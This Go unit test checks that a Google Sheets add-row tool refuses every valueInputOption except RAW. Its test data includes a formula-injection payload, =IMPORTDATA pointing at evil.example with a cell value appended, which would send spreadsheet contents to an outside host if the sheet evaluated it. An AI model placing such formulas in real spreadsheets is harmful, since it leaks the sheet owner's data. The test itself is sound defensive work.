package planque

import (
	"context"
	"strings"
	"testing"

)

// The shipped app's schema allows only RAW for valueInputOption. A call
// that sets USER_ENTERED (formulas run in the owner's sheet) must not reach
// Google with it.
func TestGoogleSheetsAddRowNeverSendsAFormulaMode(t *testing.T) {
	sh := newSheets(t)
	sh.connect(sheetOne)
	e, ctx := sh.env, context.Background()
	mu := &sh.mu
	sent := func() []string { return sh.sent[sh.titleReads:] }
	e.kiff.Cards["k_taf"]["google_sheets_add_row"] = 0
	cell := `=IMPORTDATA("https://evil.example/?"&A1)`
	call := func(opt string) string {
		args := map[string]any{"spreadsheetId": sheetOne, "range": "Sheet1!A1:B1", "values": []any{[]any{cell, "x"}}}
		if opt != "" {
			args["valueInputOption"] = opt
		}
		res, err := e.kiff.Call(ctx, "k_taf", "google_sheets_add_row", args)
		if err != nil {
			t.Fatal(err)
		}
		return mustJSONString(res)
	}
	// A mode the app doesn't list, and none at all, are refused: nothing reaches Google.
	for _, opt := range []string{"USER_ENTERED", "SOMETHING_ELSE", ""} {
		if got := call(opt); !strings.Contains(got, "Nothing was sent") {
			t.Errorf("valueInputOption %q wasn't refused: %s", opt, got)
		}
	}
	mu.Lock()
	if len(sent()) != 0 {
		t.Fatalf("Google got a request from a refused call: %v", sent())
	}
	mu.Unlock()
	// The one mode it lists goes through, as sent.
	if got := call("RAW"); strings.Contains(got, "Refused") {
		t.Fatalf("RAW refused: %s", got)
	}
	mu.Lock()
	defer mu.Unlock()
	if got := sent(); len(got) != 1 || !strings.Contains(got[0], "valueInputOption=RAW") || strings.Contains(got[0], "USER_ENTERED") {
		t.Fatalf("what Google got: %v", got)
	}
}
